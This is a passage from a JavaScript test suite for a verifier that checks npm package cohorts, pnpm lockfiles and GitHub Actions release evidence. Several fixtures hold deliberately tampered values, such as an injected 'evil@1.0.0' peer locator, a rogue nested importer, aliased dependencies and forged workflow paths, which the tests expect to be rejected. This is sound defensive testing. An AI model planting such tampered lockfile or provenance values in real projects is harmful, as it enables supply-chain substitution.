      async () => ({
        stdout: "11.18.0\n",
        stderr: "",
      }),
      { pnpmBinary: "pnpm" },
    ),
    /trusted absolute pnpm binary path/u,
  );
  await assert.rejects(
    resolvePublishedRuntimeClosure(
      candidate,
      async (_program, args, options) => {
        assert.match(options.cwd, /docs-cohort-runtime-closure-/u);
        await assert.rejects(readFile(join(options.cwd, "package.json")), { code: "ENOENT" });
        return { stdout: args[0] === "--version" ? "11.20.0\n" : "", stderr: "" };
      },
      { pnpmBinary: "/trusted/pnpm-v1" },
    ),
    /pnpm binary version is not exact/u,
  );
  assert.match(
    cohortEvidenceVerifierSource,
    /isAbsolute\(v1\)[\s\S]*isAbsolute\(v2\)[\s\S]*v1 !== v2/u,
  );
  assert.doesNotMatch(cohortEvidenceVerifierSource, /run\("pnpm"/u);
});

test("trusted live evidence verification supports only explicit Cohort v2 semantics", async () => {
  const { adapters, record, registry: candidate } = cohortV2EvidenceFixture();
  await assert.doesNotReject(
    verifyDocsCohortEvidence(candidate, registrySchema, record.cohort_id, adapters),
  );

  const forgedOwner = structuredClone(candidate);
  forgedOwner.cohorts.at(-1).assets.skill.package = "@agent-teams/docs-protocol";
  forgedOwner.cohorts.at(-1).record_digest = cohortRecordDigest(forgedOwner.cohorts.at(-1));
  await assert.rejects(
    verifyDocsCohortEvidence(forgedOwner, registrySchema, record.cohort_id, adapters),
    /JSON Schema/u,
  );
});

test("trusted changed-evidence gate requires v2 rollback and preserves v1 fix-forward", async () => {
  const fixture = cohortV2EvidenceFixture();
  await assert.doesNotReject(
    verifyChangedDocsCohortEvidence(
      fixture.previous,
      fixture.registry,
      registrySchema,
      fixture.adapters,
    ),
  );
  const noRollback = structuredClone(fixture.registry);
  noRollback.cohorts.at(-1).rollback_to = [];
  noRollback.cohorts.at(-1).record_digest = cohortRecordDigest(noRollback.cohorts.at(-1));
  await assert.rejects(
    verifyChangedDocsCohortEvidence(fixture.previous, noRollback, registrySchema, fixture.adapters),
    /V2\/V3 Cohort must declare at least one explicit rollback target/u,
  );
});

test("allows qualification before the informational eligible_after timestamp", () => {
  const candidate = registry();
  candidate.events[3].effective_at = "2026-08-16T02:00:01Z";
  let previous = null;
  for (const event of candidate.events) {
    event.previous_event_digest = previous;
    event.event_digest = cohortEventDigest(event);
    previous = event.event_digest;
  }
  assert.doesNotThrow(() =>
    validateDocsQualifiedCohorts(candidate, registrySchema, { asOf: "2026-08-16T02:00:01Z" }),
  );
});

test("allows verified evidence to qualify without a calendar cooldown event", () => {
  const candidate = registry(["PUBLISHED_UNQUALIFIED", "VERIFIED", "QUALIFIED"]);
  candidate.events[2].effective_at = "2026-08-16T01:00:01Z";
  let previous = null;
  for (const event of candidate.events) {
    event.previous_event_digest = previous;
    event.event_digest = cohortEventDigest(event);
    previous = event.event_digest;
  }
  assert.doesNotThrow(() =>
    validateDocsQualifiedCohorts(candidate, registrySchema, { asOf: "2026-08-16T01:00:01Z" }),
  );
});

test("orders mixed-precision lifecycle timestamps by instant, not text", () => {
  const candidate = registry();
  candidate.events[1].effective_at = "2026-08-16T00:00:00.100Z";
  let previous = null;
  for (const event of candidate.events) {
    event.previous_event_digest = previous;
    event.event_digest = cohortEventDigest(event);
    previous = event.event_digest;
  }
  assert.doesNotThrow(() =>
    validateDocsQualifiedCohorts(candidate, registrySchema, { asOf: "2026-08-18T00:00:00Z" }),
  );
});

test("permits delayed Cohort registration after a later emergency event", () => {
  const candidate = registry([
    "PUBLISHED_UNQUALIFIED",
    "VERIFIED",
    "COOLDOWN",
    "QUALIFIED",
    "SUSPENDED",
  ]);
  const prior = candidate.cohorts[0];
  const delayed = structuredClone(prior);
  delayed.cohort_id = "docs-2026-08-19-rc2";
  delayed.upgrade_from = [prior.cohort_id];
  delayed.rollback_to = [prior.cohort_id];
  delayed.eligible_after = "2026-08-17T00:00:00Z";
  for (const [index, entry] of delayed.packages.entries()) {
    entry.version = index === 0 ? "0.18.1-rc.0" : "0.2.1-rc.0";
    entry.provenance.registry_attestation_url = `https://registry.npmjs.org/-/npm/v1/attestations/${entry.name.replace("/", "%2f")}@${entry.version}`;
  }
  delayed.record_digest = cohortRecordDigest(delayed);
  candidate.cohorts.push(delayed);
  const event = {
    sequence: candidate.events.length + 1,
    cohort_id: delayed.cohort_id,
    state: "PUBLISHED_UNQUALIFIED",
    effective_at: "2026-08-16T00:00:00Z",
    support_until: null,
    evidence_references: ["governance/evidence/delayed-registration.json"],
    canary_evidence: [],
    previous_event_digest: candidate.events.at(-1).event_digest,
    event_digest: `sha256:${"0".repeat(64)}`,
  };
  event.event_digest = cohortEventDigest(event);
  candidate.events.push(event);
  assert.doesNotThrow(() =>
    validateDocsQualifiedCohorts(candidate, registrySchema, { asOf: "2026-08-18T03:00:00Z" }),
  );
});

test("rejects per-Cohort time reversal while allowing cross-Cohort delay", () => {
  const candidate = registry();
  candidate.events.at(-1).effective_at = "2026-08-16T01:59:59Z";
  candidate.events.at(-1).event_digest = cohortEventDigest(candidate.events.at(-1));
  assert.throws(
    () => validateDocsQualifiedCohorts(candidate, registrySchema, { asOf: "2026-08-18T00:00:00Z" }),
    /cannot move backwards/u,
  );
});

test("requires second-precision eligibility and bounded migration arrays", () => {
  const milliseconds = registry();
  milliseconds.cohorts[0].eligible_after = "2026-08-18T00:00:00.000Z";
  milliseconds.cohorts[0].record_digest = cohortRecordDigest(milliseconds.cohorts[0]);
  assert.throws(() => validateDocsQualifiedCohorts(milliseconds, registrySchema), /JSON Schema/u);

  const oversized = registry();
  oversized.cohorts[0].upgrade_from = Array.from({ length: 33 }, (_, index) => `prior-${index}`);
  oversized.cohorts[0].record_digest = cohortRecordDigest(oversized.cohorts[0]);
  assert.throws(() => validateDocsQualifiedCohorts(oversized, registrySchema), /JSON Schema/u);
});

test("accepts npm's literal-at attestation URL and rejects percent-encoded-at", () => {
  const candidate = registry();
  assert.match(
    candidate.cohorts[0].packages[0].provenance.registry_attestation_url,
    /attestations\/@agent-teams%2fengineering-foundation@/u,
  );
  const encoded = structuredClone(candidate);
  encoded.cohorts[0].packages[0].provenance.registry_attestation_url =
    encoded.cohorts[0].packages[0].provenance.registry_attestation_url.replace("/@", "/%40");
  encoded.cohorts[0].record_digest = cohortRecordDigest(encoded.cohorts[0]);
  assert.throws(
    () => validateDocsQualifiedCohorts(encoded, registrySchema, { asOf: "2026-08-18T00:00:00Z" }),
    /JSON Schema/u,
  );
});

test("binds root importer to one physical managed package resolution", () => {
  const expected = [
    { name: "@agent-teams/docs-protocol", version: "0.2.0-rc.0", integrity: INTEGRITY },
    { name: "@agent-teams/engineering-foundation", version: "0.18.0-rc.0", integrity: INTEGRITY },
  ];
  const manifest = {
    dependencies: Object.fromEntries(expected.map(({ name, version }) => [name, version])),
  };
  const rootDependencies = Object.fromEntries(
    expected.map(({ name, version }) => [
      name,
      {
        specifier: version,
        version,
      },
    ]),
  );
  const lock = YAML.parse(
    YAML.stringify({
      lockfileVersion: "9.0",
      importers: { ".": { dependencies: rootDependencies } },
      packages: Object.fromEntries(
        expected.map(({ name, version, integrity }) => [
          `${name}@${version}`,
          { resolution: { integrity } },
        ]),
      ),
    }),
  );
  assert.doesNotThrow(() => validateDocsConsumerLock(manifest, lock, expected));

  const duplicate = structuredClone(lock);
  duplicate.importers["."].dependencies[expected[0].name].version =
    `${expected[0].version}(evil@1.0.0)`;
  duplicate.packages[`${expected[0].name}@${expected[0].version}(evil@1.0.0)`] = {
    resolution: { integrity: `sha512-${"B".repeat(86)}==` },
  };
  assert.throws(
    () => validateDocsConsumerLock(manifest, duplicate, expected),
    /one root-bound physical/u,
  );

  const nested = structuredClone(lock);
  nested.importers["packages/evil"] = {
    dependencies: {
      [expected[0].name]: { specifier: "9.9.9", version: "9.9.9" },
    },
  };
  nested.packages[`${expected[0].name}@9.9.9`] = { resolution: { integrity: INTEGRITY } };
  assert.throws(() => validateDocsConsumerLock(manifest, nested, expected), /managed pin/u);
});

test("binds peer-qualified transitive locators and rejects aliased runtime edges", () => {
  const expected = cohort().packages.map(({ name, version, integrity }) => ({
    name,
    version,
    integrity,
  }));
  const lock = runtimeLock();
  lock.importers["."].devDependencies["@agent-teams/docs-protocol"].version =
    "0.2.0-rc.0(peer-package@1.0.0)";
  lock.packages["peer-package@1.0.0"] = { resolution: { integrity: `sha512-${"P".repeat(86)}==` } };
  delete lock.snapshots["@agent-teams/docs-protocol@0.2.0-rc.0"];
  lock.snapshots["@agent-teams/docs-protocol@0.2.0-rc.0(peer-package@1.0.0)"] = {
    dependencies: { "@agent-teams/engineering-foundation": "0.18.0-rc.0" },
    optionalDependencies: { "peer-package": "1.0.0" },
  };
  lock.snapshots["peer-package@1.0.0"] = {};

  const projection = docsRuntimeClosureProjection(lock, expected);
  assert.ok(
    projection.roots.some(
      ({ locator }) => locator === "@agent-teams/docs-protocol@0.2.0-rc.0(peer-package@1.0.0)",
    ),
  );
  assert.equal(projection.packageCount, 3);
  const original = docsRuntimeClosureAuthority(lock, expected).digest;
  lock.packages["peer-package@1.0.0"].resolution.integrity = `sha512-${"Q".repeat(86)}==`;
  assert.notEqual(docsRuntimeClosureAuthority(lock, expected).digest, original);

  lock.snapshots["@agent-teams/docs-protocol@0.2.0-rc.0(peer-package@1.0.0)"].optionalDependencies[
    "peer-package"
  ] = "npm:other@1.0.0";
  assert.throws(
    () => docsRuntimeClosureProjection(lock, expected),
    /bounded registry resolution|non-registry or aliased/iu,
  );
});

test("live verifier binds tarball dependency/assets and exact hosted canary evidence", async () => {
  const candidate = registry([
    "PUBLISHED_UNQUALIFIED",
    "VERIFIED",
    "COOLDOWN",
    "QUALIFIED",
    "CANARY",
  ]);
  const record = candidate.cohorts[0];
  await assert.doesNotReject(
    verifyDocsCohortEvidence(candidate, registrySchema, record.cohort_id, verifierAdapters(record)),
  );
  await assert.rejects(
    verifyDocsCohortEvidence(
      candidate,
      registrySchema,
      record.cohort_id,
      verifierAdapters(record, {
        getRepository: async (repository) => ({
          id:
            repository === "agent-teams-ai/engineering-foundation"
              ? 999
              : repository === "agent-teams-ai/agent-runtime"
                ? 1314129620
                : 1316243981,
          full_name: repository,
          default_branch: "main",
        }),
      }),
    ),
    /provenance source/iu,
  );
  await assert.rejects(
    verifyDocsCohortEvidence(
      candidate,
      registrySchema,
      record.cohort_id,
      verifierAdapters(record, {
        getRepository: async (repository) => ({
          id:
            repository === "agent-teams-ai/.github"
              ? 999
              : repository === "agent-teams-ai/agent-runtime"
                ? 1314129620
                : 1316243988,
          full_name: repository,
          default_branch: "main",
        }),
      }),
    ),
    /workflow repository identity/iu,
  );
  const adaptersWithRecreatedRunRepository = verifierAdapters(record);
  const getWorkflowRun = adaptersWithRecreatedRunRepository.getWorkflowRun;
  adaptersWithRecreatedRunRepository.getWorkflowRun = async (repository, runId, attempt) => {
    const run = await getWorkflowRun(repository, runId, attempt);
    return repository === "agent-teams-ai/engineering-foundation"
      ? { ...run, repository: { ...run.repository, id: 999 } }
      : run;
  };
  await assert.rejects(
    verifyDocsCohortEvidence(
      candidate,
      registrySchema,
      record.cohort_id,
      adaptersWithRecreatedRunRepository,
    ),
    /live release workflow run/iu,
  );
  await assert.rejects(
    verifyDocsCohortEvidence(
      candidate,
      registrySchema,
      record.cohort_id,
      verifierAdapters(record, {
        resolveRuntimeClosure: async () => ({
          ...runtimeClosureEvidence(),
          authority: {
            ...record.runtime_closure,
            digest: `sha256:${"f".repeat(64)}`,
          },
        }),
      }),
    ),
    /runtime closure differs/iu,
  );
  await assert.rejects(
    verifyDocsCohortEvidence(
      candidate,
      registrySchema,
      record.cohort_id,
      verifierAdapters(record, {
        isDefaultBranchAncestor: async (repository) =>
          repository === "agent-teams-ai/engineering-foundation",
      }),
    ),
    /not merged/u,
  );
  await assert.rejects(
    verifyDocsCohortEvidence(
      candidate,
      registrySchema,
      record.cohort_id,
      verifierAdapters(record, {
        getCheckRuns: async () => [
          {
            id: 456,
            head_sha: "7".repeat(40),
            name: "docs-protocol / docs-protocol-check",
            app: { id: 999 },
            conclusion: "success",
            html_url: "https://github.com/agent-teams-ai/agent-runtime/actions/runs/123/job/456",
          },
        ],
      }),
    ),
    /exactly bind/u,
  );
  await assert.rejects(
    verifyDocsCohortEvidence(
      candidate,
      registrySchema,
      record.cohort_id,
      verifierAdapters(record, {
        readPublishedPackage: async (_entry, paths) =>
          new Map(
            paths.map((path) => [
              path,
              Buffer.from(
                path === "package.json"
                  ? JSON.stringify({
                      dependencies: {
                        "@agent-teams/engineering-foundation": "^0.18.0",
                      },
                    })
                  : ASSET_CONTENTS[path],
              ),
            ]),
          ),
      }),
    ),
    /depend on exact/u,
  );
  await assert.rejects(
    verifyDocsCohortEvidence(
      candidate,
      registrySchema,
      record.cohort_id,
      verifierAdapters(record, { readRepositoryFile: async () => Buffer.from("forged\n") }),
    ),
    /caller bytes differ/u,
  );
  await assert.rejects(
    verifyDocsCohortEvidence(
      candidate,
      registrySchema,
      record.cohort_id,
      verifierAdapters(record, {
        getLatestWorkflowRun: async () => ({
          id: 123,
          head_sha: "7".repeat(40),
          head_branch: "main",
          event: "push",
          conclusion: "success",
          workflow_id: 789,
          path: ".github/workflows/forged.yml",
          repository: { id: 1314129620, full_name: "agent-teams-ai/agent-runtime" },
        }),
      }),
    ),
    /Actions run does not exactly bind/u,
  );
  await assert.rejects(
    verifyDocsCohortEvidence(
      candidate,
      registrySchema,
      record.cohort_id,
      verifierAdapters(record, {
        getWorkflowRun: async (repository) =>
          repository === "agent-teams-ai/engineering-foundation"
            ? {
                id: 123,
                run_attempt: 2,
                head_sha: "1".repeat(40),
                head_branch: "main",
                event: "push",
                conclusion: "success",
                path: ".github/workflows/forged-release.yml",
                repository: { id: 1316243988, full_name: repository },
              }
            : {
                id: 123,
                head_sha: "7".repeat(40),
                head_branch: "main",
                event: "push",
                conclusion: "success",
                workflow_id: 789,
                path: ".github/workflows/docs-protocol.yml",
                repository: { id: 1314129620, full_name: repository },
              },
      }),
    ),
    /live release workflow run does not bind/u,
  );
});

test("v2 verifies failed origins reconciled by a later exact successful release", async () => {
  const { registry: candidate, record, adapters } = cohortV2EvidenceFixture();
  await assert.doesNotReject(
    verifyDocsCohortEvidence(candidate, registrySchema, record.cohort_id, adapters),
  );
  for (const entry of record.packages) {
    entry.provenance.reconciliation = { workflow_run_attempt: 2, release_job_id: 777 };
  }
  record.record_digest = cohortRecordDigest(record);
  await assert.doesNotReject(
    verifyDocsCohortEvidence(candidate, registrySchema, record.cohort_id, adapters),
  );
  record.packages[0].provenance.reconciliation.workflow_run_attempt = 1;
  record.record_digest = cohortRecordDigest(record);
  await assert.rejects(
    verifyDocsCohortEvidence(candidate, registrySchema, record.cohort_id, adapters),
    /strictly later/iu,
  );
});

test("v2 verifies cancelled origins reconciled by a later exact successful release", async () => {
  const { registry: candidate, record, adapters } = cohortV2EvidenceFixture();
  for (const entry of record.packages) {
    entry.provenance.reconciliation = { workflow_run_attempt: 2, release_job_id: 777 };
  }
  record.record_digest = cohortRecordDigest(record);
  const getWorkflowRun = adapters.getWorkflowRun;
  const getWorkflowAttemptJobs = adapters.getWorkflowAttemptJobs;
  adapters.getWorkflowRun = async (repository, runId, attempt) => {
    const run = await getWorkflowRun(repository, runId, attempt);
    return repository === "agent-teams-ai/engineering-foundation" && attempt === 1
      ? { ...run, conclusion: "cancelled" }
      : run;
  };
  adapters.getWorkflowAttemptJobs = async (repository, runId, attempt) => {
    const jobs = await getWorkflowAttemptJobs(repository, runId, attempt);
    return attempt === 1 ? jobs.map((job) => ({ ...job, conclusion: "cancelled" })) : jobs;
  };
  await assert.doesNotReject(
    verifyDocsCohortEvidence(candidate, registrySchema, record.cohort_id, adapters),
  );
});

test("binds a recovered package release to immutable failed and successful attempts", async () => {
  const candidate = reconciledRegistry();
  const record = candidate.cohorts[0];
  const calls = [];
  const adapters = verifierAdapters(record);
  const getWorkflowRun = adapters.getWorkflowRun;
  const getWorkflowAttemptJobs = adapters.getWorkflowAttemptJobs;
  adapters.getWorkflowRun = async (repository, runId, attempt) => {
    calls.push(["run", runId, attempt]);
    return getWorkflowRun(repository, runId, attempt);
  };
  adapters.getWorkflowAttemptJobs = async (repository, runId, attempt) => {
    calls.push(["jobs", runId, attempt]);
    return getWorkflowAttemptJobs(repository, runId, attempt);
  };
  await assert.doesNotReject(
    verifyDocsCohortEvidence(candidate, registrySchema, record.cohort_id, adapters),
  );
  assert.deepEqual(
    new Set(calls.map(([kind, runId, attempt]) => `${kind}:${runId}:${attempt}`)),
    new Set(["run:123:1", "jobs:123:1", "run:123:2", "jobs:123:2"]),
  );
  assert.match(
    cohortEvidenceVerifierSource,
    /actions\/runs\/\$\{runId\}\/attempts\/\$\{attempt\}/u,
  );
  assert.match(
    cohortEvidenceVerifierSource,
    /actions\/runs\/\$\{runId\}\/attempts\/\$\{attempt\}\/jobs\?per_page=100/u,
  );
});

test("fails closed for invalid recovered package release evidence", async (context) => {
  const cases = [
    [
      "successful origin",
      {
        run: (run, attempt) => (attempt === 1 ? { ...run, conclusion: "success" } : run),
        message: /origin release attempt.*terminal unsuccessful/iu,
      },
    ],
    [
      "cancelled origin with failed job",
      {
        run: (run, attempt) => (attempt === 1 ? { ...run, conclusion: "cancelled" } : run),
        message: /matching terminal unsuccessful release job/iu,
      },
    ],
    [
      "wrong origin branch",
      {
        run: (run, attempt) => (attempt === 1 ? { ...run, head_branch: "release" } : run),
        message: /origin release attempt.*terminal unsuccessful/iu,
      },
    ],
    [
      "wrong origin job SHA",
      {
        jobs: (jobs, attempt) =>
          attempt === 1 ? [{ ...jobs[0], head_sha: "9".repeat(40) }] : jobs,
        message: /matching terminal unsuccessful release job/iu,
      },
    ],
    [
      "wrong origin job name",
      {
        jobs: (jobs, attempt) => (attempt === 1 ? [{ ...jobs[0], name: "publish" }] : jobs),
        message: /matching terminal unsuccessful release job/iu,
      },
    ],
    [
      "wrong origin job attempt",
      {
        jobs: (jobs, attempt) => (attempt === 1 ? [{ ...jobs[0], run_attempt: 2 }] : jobs),
        message: /matching terminal unsuccessful release job/iu,
      },
    ],
    [
      "duplicate origin release job",
      {
        jobs: (jobs, attempt) => (attempt === 1 ? [...jobs, { ...jobs[0], id: 701 }] : jobs),
        message: /matching terminal unsuccessful release job/iu,
      },
    ],
    [
      "incomplete origin job",
      {
        jobs: (jobs, attempt) => (attempt === 1 ? [{ ...jobs[0], status: "in_progress" }] : jobs),
        message: /matching terminal unsuccessful release job/iu,
      },
    ],
    [
      "successful origin job",
      {
        jobs: (jobs, attempt) => (attempt === 1 ? [{ ...jobs[0], conclusion: "success" }] : jobs),
        message: /matching terminal unsuccessful release job/iu,
      },
    ],
    [
      "skipped origin job",
      {
        jobs: (jobs, attempt) => (attempt === 1 ? [{ ...jobs[0], conclusion: "skipped" }] : jobs),
        message: /matching terminal unsuccessful release job/iu,
      },
    ],
    [
      "wrong origin job URL",
      {
        jobs: (jobs, attempt) =>
          attempt === 1 ? [{ ...jobs[0], html_url: "https://example.com/job/700" }] : jobs,
        message: /matching terminal unsuccessful release job/iu,
      },
    ],
    [
      "mutable latest run",
      {
        run: (run, attempt) => (attempt === 2 ? { ...run, run_attempt: 3 } : run),
        message: /reconciliation run/iu,
      },
    ],
    [
      "wrong reconciled source SHA",
      {
        run: (run, attempt) => (attempt === 2 ? { ...run, head_sha: "9".repeat(40) } : run),
        message: /reconciliation run/iu,
      },
    ],
    [
      "wrong reconciled branch",
      {
        run: (run, attempt) => (attempt === 2 ? { ...run, head_branch: "release" } : run),
        message: /reconciliation run/iu,
      },
    ],
    [
      "wrong reconciled workflow path",
      {
        run: (run, attempt) =>
          attempt === 2 ? { ...run, path: ".github/workflows/other.yml" } : run,
        message: /reconciliation run/iu,
      },
    ],
    [
      "wrong reconciled repository",
      {
        run: (run, attempt) =>
          attempt === 2 ? { ...run, repository: { ...run.repository, id: 999 } } : run,
        message: /reconciliation run/iu,
      },
    ],
    [
      "non-terminal reconciled run",
      {
        run: (run, attempt) => (attempt === 2 ? { ...run, status: "in_progress" } : run),
        message: /reconciliation run/iu,
      },
    ],
    [
      "wrong reconciled run URL",
      {
        run: (run, attempt) =>
          attempt === 2 ? { ...run, html_url: `${run.html_url}/attempts/2` } : run,
        message: /reconciliation run/iu,
      },
    ],
    [
      "duplicate release job",
      {
        jobs: (jobs, attempt) => (attempt === 2 ? [...jobs, { ...jobs[0], id: 778 }] : jobs),
        message: /exactly one successful release job/iu,
      },
    ],
    [
      "wrong release job id",
      {
        jobs: (jobs, attempt) => (attempt === 2 ? [{ ...jobs[0], id: 778 }] : jobs),
        message: /exactly one successful release job/iu,
      },
    ],
    [
      "wrong release job name",
      {
        jobs: (jobs, attempt) => (attempt === 2 ? [{ ...jobs[0], name: "publish" }] : jobs),
        message: /exactly one successful release job/iu,
      },
    ],
    [
      "skipped release job",
      {
        jobs: (jobs, attempt) => (attempt === 2 ? [{ ...jobs[0], conclusion: "skipped" }] : jobs),
        message: /exactly one successful release job/iu,
      },
    ],
    [
      "wrong release job attempt",
      {
        jobs: (jobs, attempt) => (attempt === 2 ? [{ ...jobs[0], run_attempt: 3 }] : jobs),
        message: /exactly one successful release job/iu,
      },
    ],
    [
      "wrong release job SHA",
      {
        jobs: (jobs, attempt) =>
          attempt === 2 ? [{ ...jobs[0], head_sha: "9".repeat(40) }] : jobs,
        message: /exactly one successful release job/iu,
      },
    ],
    [
      "wrong release job URL",
      {
        jobs: (jobs, attempt) =>
          attempt === 2 ? [{ ...jobs[0], html_url: "https://example.com/job/777" }] : jobs,
        message: /exactly one successful release job/iu,
      },
    ],
  ];
  for (const [name, mutation] of cases) {
    await context.test(name, async () => {
      const candidate = reconciledRegistry();
      const record = candidate.cohorts[0];
      const adapters = verifierAdapters(record);
      const getWorkflowRun = adapters.getWorkflowRun;
      const getWorkflowAttemptJobs = adapters.getWorkflowAttemptJobs;
      adapters.getWorkflowRun = async (repository, runId, attempt) =>
        mutation.run?.(await getWorkflowRun(repository, runId, attempt), attempt) ??
        getWorkflowRun(repository, runId, attempt);
      adapters.getWorkflowAttemptJobs = async (repository, runId, attempt) =>
        mutation.jobs?.(await getWorkflowAttemptJobs(repository, runId, attempt), attempt) ??
        getWorkflowAttemptJobs(repository, runId, attempt);
      await assert.rejects(
        verifyDocsCohortEvidence(candidate, registrySchema, record.cohort_id, adapters),
        mutation.message,
      );
    });
  }
});

test("requires a strictly later reconciliation attempt and complete schema binding", async () => {
  const sameAttempt = reconciledRegistry();
  sameAttempt.cohorts[0].packages[0].provenance.reconciliation.workflow_run_attempt = 1;
  sameAttempt.cohorts[0].record_digest = cohortRecordDigest(sameAttempt.cohorts[0]);
  await assert.rejects(
    verifyDocsCohortEvidence(
      sameAttempt,
      registrySchema,
      sameAttempt.cohorts[0].cohort_id,
      verifierAdapters(sameAttempt.cohorts[0]),
    ),
    /strictly later/iu,
  );

  for (const field of ["workflow_run_attempt", "release_job_id"]) {
    const incomplete = reconciledRegistry();
    delete incomplete.cohorts[0].packages[0].provenance.reconciliation[field];
    incomplete.cohorts[0].record_digest = cohortRecordDigest(incomplete.cohorts[0]);
    assert.throws(
      () =>
        validateDocsQualifiedCohorts(incomplete, registrySchema, { asOf: "2026-08-18T00:00:00Z" }),
      /JSON Schema/u,
    );
  }

  const invalidReconciliations = [
    { workflow_run_attempt: 0, release_job_id: 777 },
    { workflow_run_attempt: 1.5, release_job_id: 777 },
    { workflow_run_attempt: "2", release_job_id: 777 },
    { workflow_run_attempt: 2, release_job_id: 0 },
    { workflow_run_attempt: 2, release_job_id: 1.5 },
    { workflow_run_attempt: 2, release_job_id: "777" },
    { workflow_run_attempt: 2, release_job_id: 777, unexpected: true },
  ];
  for (const reconciliation of invalidReconciliations) {
    const invalid = reconciledRegistry();
    invalid.cohorts[0].packages[0].provenance.reconciliation = reconciliation;
    assert.throws(
      () => validateDocsQualifiedCohorts(invalid, registrySchema, { asOf: "2026-08-18T00:00:00Z" }),
      /JSON Schema/u,
    );
  }
});

test("qualifies only deployable fix-forward transition catalogs", async () => {
  const missing = registryWithFixForwardSuccessor();
  const missingRecord = missing.cohorts[1];
  const emptyCatalog = Buffer.from(ASSET_CONTENTS["assets/transition-catalog.json"]);
  missingRecord.assets.transition_catalog.digest = `sha256:${createHash("sha256")
    .update(emptyCatalog)
    .digest("hex")}`;
  missingRecord.record_digest = cohortRecordDigest(missingRecord);
  assert.doesNotThrow(() =>
    validateDocsQualifiedCohorts(missing, registrySchema, { asOf: "2026-08-18T02:00:00Z" }),
  );
  await assert.rejects(
    verifyDocsCohortEvidence(
      missing,
      registrySchema,
      missingRecord.cohort_id,
      verifierAdapters(missingRecord, {
        readPublishedPackage: publishedReader(missingRecord, emptyCatalog),
      }),
    ),
    /does not bundle required upgrade origin/u,
  );

  const candidate = registryWithFixForwardSuccessor();
  const prior = candidate.cohorts[0];
  const record = candidate.cohorts[1];
  const projection = qualifiedCohortProjection(candidate, prior.cohort_id, {
    asOf: "2026-08-18T02:00:00Z",
  });
  const historicalCaller = Buffer.from(
    "uses: agent-teams-ai/.github/.github/workflows/docs-protocol-check.yml@" +
      "2".repeat(40) +
      "\n",
  );
  const bundle = {
    cohort: projection,
    skillPath: `assets/history/${prior.assets.skill.digest.replace(":", "-")}/skill.md`,
    skillDigest: prior.assets.skill.digest,
    callerWorkflowPath: `assets/history/${prior.assets.caller_workflow.rendered_digest.replace(
      ":",
      "-",
    )}/caller.yml`,
    callerWorkflowDigest: prior.assets.caller_workflow.rendered_digest,
    ...canonicalDocsManagedAssetDigests({
      profilePath: QUALIFIED_DOCS_PROFILE_PATH,
      skillPath: QUALIFIED_DOCS_SKILL_PATH,
    }),
  };
  const transitionBytes = Buffer.from(
    `${JSON.stringify({
      currentSourceExecutors: [],
      directTargetBundles: [bundle],
      schemaVersion: 1,
    })}\n`,
  );
  record.assets.transition_catalog.digest = `sha256:${createHash("sha256")
    .update(transitionBytes)
    .digest("hex")}`;
  record.record_digest = cohortRecordDigest(record);
  const extraFiles = {
    [bundle.skillPath]: ASSET_CONTENTS["skills/docs/SKILL.md"],
    [bundle.callerWorkflowPath]: historicalCaller,
  };
  await assert.doesNotReject(
    verifyDocsCohortEvidence(
      candidate,
      registrySchema,
      record.cohort_id,
      verifierAdapters(record, {
        readPublishedPackage: publishedReader(record, transitionBytes, extraFiles),
      }),
    ),
  );

  for (const [field, digest] of [
    ["agentsRouteDigest", `sha256:${"c".repeat(64)}`],
    ["docsScriptsDigest", `sha256:${"d".repeat(64)}`],
  ]) {
    const forgedBytes = Buffer.from(
      `${JSON.stringify({
        currentSourceExecutors: [],
        directTargetBundles: [{ ...bundle, [field]: digest }],
        schemaVersion: 1,
      })}\n`,
    );
    record.assets.transition_catalog.digest = `sha256:${createHash("sha256")
      .update(forgedBytes)
      .digest("hex")}`;
    record.record_digest = cohortRecordDigest(record);
    await assert.rejects(
      verifyDocsCohortEvidence(
        candidate,
        registrySchema,
        record.cohort_id,
        verifierAdapters(record, {
          readPublishedPackage: publishedReader(record, forgedBytes, extraFiles),
        }),
      ),
      /published transition asset digests are invalid/u,
    );
  }

  record.assets.transition_catalog.digest = `sha256:${createHash("sha256")
    .update(transitionBytes)
    .digest("hex")}`;
  record.rollback_to = [prior.cohort_id];
  record.record_digest = cohortRecordDigest(record);
  await assert.rejects(
    verifyChangedDocsCohortEvidence(
      registry(),
      candidate,
      registrySchema,
      verifierAdapters(record, {
        readPublishedPackage: publishedReader(record, transitionBytes, extraFiles),
      }),
    ),
    /new V1 Cohort must declare explicit fix-forward/u,
  );

  const previous = structuredClone(candidate);
  const promoted = structuredClone(candidate);
  const verifiedEvent = {
    sequence: promoted.events.length + 1,
    cohort_id: record.cohort_id,
    state: "VERIFIED",
    effective_at: "2026-08-16T01:00:00Z",
    support_until: null,
    evidence_references: ["governance/evidence/stable1-verified.json"],
    canary_evidence: [],
    previous_event_digest: promoted.events.at(-1).event_digest,
    event_digest: `sha256:${"0".repeat(64)}`,
  };
  verifiedEvent.event_digest = cohortEventDigest(verifiedEvent);
  promoted.events.push(verifiedEvent);
  const promotedRecord = promoted.cohorts[1];
  await assert.doesNotReject(
    verifyChangedDocsCohortEvidence(
      previous,
      promoted,
      registrySchema,
      verifierAdapters(promotedRecord, {
        readPublishedPackage: publishedReader(promotedRecord, transitionBytes, extraFiles),
      }),
    ),
  );
});

test("live append verification covers each Cohort touched by new records or events", async () => {
  const current = registry();
  let signatureVerifications = 0;
  const changed = await verifyChangedDocsCohortEvidence(
    structuredClone(emptyRegistry),
    current,
    registrySchema,
    verifierAdapters(current.cohorts[0], {
      verifySignatures: async (packages) => {
        signatureVerifications += 1;
        return verifierAdapters(current.cohorts[0]).verifySignatures(packages);
      },
    }),
  );
  assert.deepEqual(changed, [current.cohorts[0].cohort_id]);
  assert.equal(signatureVerifications, 1);
});

test("rejects a known unsafe historical reusable workflow revision", async () => {
  const candidate = registry();
  await assert.rejects(
    verifyDocsCohortEvidence(
      candidate,
      registrySchema,
      candidate.cohorts[0].cohort_id,
      verifierAdapters(candidate.cohorts[0], {
        getWorkflowSource: async () =>
          Buffer.from(`name: Documentation Protocol Check
on:
  workflow_call:
permissions:
  contents: read
jobs:
  docs-protocol-check:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@2679c8bc1e432091271d2f68ef904694e4d5838e
      - run: pnpm install
      - run: pnpm docs:protocol:check
`),
      }),
    ),
    /qualified safe closure/u,
  );
});

test("rejects raw registry provenance that differs from the verified npm audit bundle", async () => {
  const candidate = registry();
  const record = candidate.cohorts[0];
  const adapters = verifierAdapters(record);
  await assert.rejects(
    verifyDocsCohortEvidence(candidate, registrySchema, record.cohort_id, {
      ...adapters,
      fetchJson: async (url) => {
        const raw = await adapters.fetchJson(url);
